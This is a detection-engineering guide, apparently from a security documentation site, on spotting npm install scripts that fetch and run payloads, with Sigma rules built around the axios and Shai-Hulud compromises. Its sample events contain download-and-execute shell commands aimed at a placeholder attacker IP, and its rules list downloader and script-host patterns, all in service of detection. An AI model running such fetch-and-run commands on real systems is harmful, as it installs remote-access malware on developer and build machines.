---
icon: shield
title: Package install scripts
description: Catch npm packages whose install scripts download and run a payload on developer machines and build workers.
badges: ["T1195.001", "npm", "macOS", "Linux", "Windows", "filters"]
attack: ["T1195.001"]
---

> [!TIP] Page summary
> - Alert when `node` starts a shell whose command line downloads something or runs AppleScript.
> - On Windows, alert when `node.exe` starts `cmd.exe` with a script host or a downloader.
> - Block dependency install scripts by default and wait a day before you install new versions. The poisoned axios releases were gone after three hours.

A developer may have installed a compromised npm package without ever importing it. To find out whether its code ran, start with the installation itself. Where lifecycle scripts are enabled, npm can run the package's `preinstall` and `postinstall` commands during `npm install`, before the application uses the package.

Finding the resulting download in a process tree takes a little care. The installer may have started a shell that launched the program that made the request. Follow the chain before you decide which process should appear in the parent field.

On 31 March 2026 two releases of axios pulled in `plain-crypto-js`, whose install hook ran `node setup.js` and fetched a remote access tool for macOS, Windows or Linux ([Microsoft](https://www.microsoft.com/en-us/security/blog/2026/04/01/mitigating-the-axios-npm-supply-chain-compromise/)).

<Flow title="Processes of a malicious npm install" :steps="[
  { label: 'npm install', sub: 'Runs in node', kind: 'process' },
  { label: 'sh -c', sub: 'node setup.js', kind: 'process' },
  { label: 'node setup.js', sub: 'Dropper', kind: 'process' },
  { label: 'sh -c', sub: 'curl and run', kind: 'process', accent: true }
]" />

## Logs to collect

<LogsToCollect />

## Common rule failures

A rule that looks for `curl` as a direct child of `npm install` misses both droppers below. Follow the process tree to see why. npm starts a shell, which launches a second `node` process. That `node` process starts another shell for the download. Compare the parent of `curl` in each event with the `npm install` process the rule expects.

```sigma live exercise focus="5-13"
title: Download tool started by npm install
logsource:
  category: process_creation
detection:
  selection:
    ParentCommandLine|contains:
      - 'npm install'
      - 'npm ci'
    Image|endswith:
      - '/curl'
      - '/wget'
      - '/osascript'
  condition: selection
level: high
```
```json events
[
  {"_expect": false, "_note": "npm runs the package's install hook, as it does for harmless packages", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install axios", "CommandLine": "sh -c node setup.js", "User": "jdoe"},
  {"_expect": true, "_note": "The Linux dropper downloads and starts its payload", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "User": "builder"},
  {"_expect": false, "_note": "curl runs next, and its parent is the dropper's shell. The event above is the one to catch", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "ParentCommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "CommandLine": "curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": true, "_note": "The macOS dropper starts its AppleScript", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c nohup osascript \"/tmp/6202033\" > /dev/null 2>&1 &", "User": "jdoe"},
  {"_expect": false, "_note": "A developer downloads a file by hand", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "ParentCommandLine": "-zsh", "CommandLine": "curl -O https://example.com/data.json", "User": "jdoe"}
]
```

Before reading on, try to match both droppers with fields that are on their own events.

## Shells started by node

> [!SUCCESS]- Show the answer
> Match the shell that `node` starts, and read the download from the shell's own command line. Node's `exec()` runs its command through `/bin/sh -c` on macOS and Linux, so one event holds the parent, the shell and the payload's command.

```sigma live focus="6-26"
title: node starts a shell that downloads or runs AppleScript
id: e4b06c92-8d17-4a5f-b3c8-51f7a9d0e263
logsource:
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith: '/node'
  selection_shell:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
      - '/zsh'
  selection_command:
    CommandLine|contains:
      - 'curl '
      - 'wget '
      - 'osascript '
  selection_direct:
    Image|endswith:
      - '/curl'
      - '/wget'
      - '/osascript'
  condition: selection_parent and ((selection_shell and selection_command) or selection_direct)
level: high
```
```json events
[
  {"_expect": false, "_note": "npm runs the package's install hook, as it does for harmless packages", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install axios", "CommandLine": "sh -c node setup.js", "User": "jdoe"},
  {"_expect": true, "_note": "The Linux dropper downloads and starts its payload", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "User": "builder"},
  {"_expect": false, "_note": "curl runs next, and its parent is the dropper's shell. The event above is the one to catch", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "ParentCommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "CommandLine": "curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": true, "_note": "The macOS dropper starts its AppleScript", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c nohup osascript \"/tmp/6202033\" > /dev/null 2>&1 &", "User": "jdoe"},
  {"_expect": true, "_note": "A package puts the download straight into its postinstall field", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install", "CommandLine": "sh -c curl -s http://203.0.113.40/i.sh | sh", "User": "builder"},
  {"_expect": true, "_note": "A dropper calls spawn('curl'), which needs no shell", "Image": "/usr/bin/curl", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "curl -o /tmp/ld.py http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": false, "_note": "The Contoso SDK fetches its native library", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm ci", "CommandLine": "sh -c curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz", "User": "builder"},
  {"_expect": false, "_note": "A local service checks its own health", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node server.js", "CommandLine": "/bin/sh -c curl -s http://localhost:3000/health", "User": "app"}
]
```
```yaml filter focus="7-15"
title: Known downloads from node on developer and build hosts
logsource:
  category: process_creation
filter:
  rules:
    - e4b06c92-8d17-4a5f-b3c8-51f7a9d0e263 # node starts a shell that downloads or runs AppleScript
  selection:
    ParentImage|endswith: '/node'
    CommandLine:
      - 'sh -c curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz'
      - 'curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz'
      - '/bin/sh -c curl -s http://localhost:3000/health'
      - 'curl -s http://localhost:3000/health'
  condition: not selection
```

Start with a week of results from developer machines. Coding agents and editors built on Node often run `curl` through a shell, so you'll need to identify which commands belong to them before paging on the results.

Notice that each command appears twice in the filter. If `sh` replaces itself with a single `curl` process, you'll see `node` as the parent of the download. The rule covers both forms, so a single download can produce two alerts. Group them by host and parent process.

Use the full command line for the exception. Filtering on `localhost` alone would hide unrelated commands that mention the same word. On build workers, where the same few packages are installed on each run, you can usually page on the rule from the start.

## Windows install scripts

`exec()` uses `cmd.exe /d /s /c` on Windows. The axios dropper there wrote a VBScript to `%TEMP%` and ran it with `cscript`. It also copied `powershell.exe` to `C:\ProgramData\wt.exe`, which a rule on [renamed binaries](/docs/deeper/renamed) sees.

```sigma live focus="6-19"
title: node.exe starts a script host or downloader
logsource:
  product: windows
  category: process_creation
detection:
  selection_shell:
    ParentImage|endswith: '\node.exe'
    Image|endswith: '\cmd.exe'
  selection_command:
    CommandLine|contains:
      - 'cscript'
      - 'wscript'
      - 'mshta'
      - 'curl '
      - 'bitsadmin'
      - 'Invoke-WebRequest'
      - 'DownloadString'
      - ' irm '
      - '"irm '
      - ' iwr '
      - '"iwr '
      - '|iex'
      - '| iex'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "The dropper runs its VBScript", "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Program Files\\nodejs\\node.exe", "ParentCommandLine": "node setup.js", "CommandLine": "C:\\Windows\\system32\\cmd.exe /d /s /c \"cscript \"C:\\Users\\jdoe\\AppData\\Local\\Temp\\6202033.vbs\" //nologo\"", "User": "CONTOSO\\jdoe"},
  {"_expect": true, "_note": "A worm's preinstall script installs the Bun runtime", "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Program Files\\nodejs\\node.exe", "ParentCommandLine": "node setup_bun.js", "CommandLine": "C:\\Windows\\system32\\cmd.exe /d /s /c \"powershell -c \"irm bun.sh/install.ps1|iex\"\"", "User": "CONTOSO\\jdoe"},
  {"_expect": false, "_note": "A build tool finishes its install", "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Program Files\\nodejs\\node.exe", "ParentCommandLine": "node C:\\Program Files\\nodejs\\node_modules\\npm\\bin\\npm-cli.js install", "CommandLine": "C:\\Windows\\system32\\cmd.exe /d /s /c node install.js", "User": "CONTOSO\\jdoe"},
  {"_expect": false, "_note": "A development server asks for the version of Git", "Image": "C:\\Windows\\System32\\cmd.exe", "ParentImage": "C:\\Program Files\\nodejs\\node.exe", "ParentCommandLine": "node server.js", "CommandLine": "C:\\Windows\\system32\\cmd.exe /d /s /c \"git --version\"", "User": "CONTOSO\\jdoe"}
]
```

## Payloads without a shell

A dropper that stays in JavaScript can fetch its payload with Node's own HTTP client, and both rules miss it. A hook that runs `./install.sh` gets past them too, as `curl` then has the script's shell as its parent.

[Shai-Hulud 2.0](https://www.microsoft.com/en-us/security/blog/2025/12/09/shai-hulud-2-0-guidance-for-detecting-investigating-and-defending-against-the-supply-chain-attack/) was visible for one step. Its `preinstall` script had a shell run `curl -fsSL https://bun.sh/install | bash`, but only on hosts without the Bun runtime, and the credential theft then ran inside Bun. Detect what such a payload has to touch.

<Cards>
<Card href="/docs/deeper/secrets-sweeps">One login reading several credential stores within minutes, whichever program does it.</Card>
<Card href="/docs/deeper/launch-agents">Property lists that keep a payload running on a Mac.</Card>
<Card href="/docs/deeper/egress">First-seen destinations from build workers.</Card>
</Cards>

## Blocking install scripts

Package managers now have the control that would have stopped the axios hook. Check which version your build images carry, as an old npm runs every script.

| Tool | Dependency install scripts | Delay for new versions |
| --- | --- | --- |
| npm 12 and later | Blocked unless the project's `allowScripts` lists the package | `min-release-age`, in days, off by default |
| npm 11.10 and later | Run by default. Set `ignore-scripts=true` | `min-release-age`, in days, off by default |
| pnpm 11 | Blocked unless `allowBuilds` lists the package | `minimumReleaseAge`, 1,440 minutes by default |
| Bun | Blocked outside `trustedDependencies` and a built-in list | `minimumReleaseAge`, in seconds, off by default |

A delay gives maintainers time to withdraw a release before your build picks it up. In the axios case a day would have been enough. The maintainers' [timeline](https://github.com/axios/axios/issues/10636) puts the first bad release at 00:21 UTC and its removal at 03:15. A delay also helps with code that runs on import if the release is withdrawn in time, whereas blocking install scripts alone won't cover that case.

## Hunting tips

- Search the lockfiles in your repositories for the bad version as well as the endpoints. A build worker that ran it may already be gone.
- Don't trust `package.json` on an affected host. The axios dropper deleted `setup.js` and put a clean manifest in its place.
- List the distinct `sh -c` commands whose parent is `npm install` or `npm ci` over a month. That is your set of install scripts, and a new entry on a build worker is a good lead.
- Rotate each secret the install could read, `.npmrc` tokens included, when the rule fires on a build worker.

## Testing the rules

The rules pass the sample events, but they haven't been tested on a real Mac or Windows host yet. Check how your own sensor records the parent and child before relying on the results.

Make a package whose hook calls `curl` on a closed local port. On a Mac or Linux host with Node, check that the project can run its own scripts and that your sensor records the shell command. You should then see the alert even if the project blocks scripts from dependencies.

```bash
mkdir install-script-test && cd install-script-test
```

```bash
echo 'require("child_process").exec("curl -s http://localhost:9/test")' > setup.js
```

```bash
echo '{"name":"install-script-test","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}' > package.json
```

```bash
npm install
```

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Axios NPM Compromise Indicators - macOS](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2026/Malware/Axios-NPM-Compromise/proc_creation_macos_axios_npm_compromise_indicators.yml) | SigmaHQ/sigma | File names and commands of the axios dropper. The folder also has Linux and Windows versions |
| [Shai-Hulud Malicious Bun Execution - Linux](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2025/Malware/Shai-Hulud/proc_creation_lnx_mal_shai_hulud_malicious_node_bun_execution.yml) | SigmaHQ/sigma | The worm's script names under Bun and Node |

## References

- [Microsoft: Mitigating the Axios npm supply chain compromise](https://www.microsoft.com/en-us/security/blog/2026/04/01/mitigating-the-axios-npm-supply-chain-compromise/)
- [axios: Post mortem of the npm compromise](https://github.com/axios/axios/issues/10636)
- [Microsoft: Shai-Hulud 2.0 guidance](https://www.microsoft.com/en-us/security/blog/2025/12/09/shai-hulud-2-0-guidance-for-detecting-investigating-and-defending-against-the-supply-chain-attack/)
- [npm: How scripts run](https://github.com/npm/cli/blob/latest/docs/lib/content/using-npm/scripts.md)
- [npm: Changelog, install scripts blocked in version 12](https://github.com/npm/cli/blob/latest/CHANGELOG.md)
- [pnpm: Build settings](https://github.com/pnpm/pnpm.io/blob/main/docs/settings/build.md)
- [Bun: Lifecycle scripts](https://github.com/oven-sh/bun/blob/main/docs/pm/lifecycle.mdx)
- [Node.js: child_process](https://github.com/nodejs/node/blob/main/doc/api/child_process.md)
- [Elastic: Curl Download Activity from npm Package Install](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/command_and_control_curl_download_from_npm_install.toml)
- [ATT&CK T1195.001: Compromise Software Dependencies and Development Tools](https://attack.mitre.org/techniques/T1195/001/)
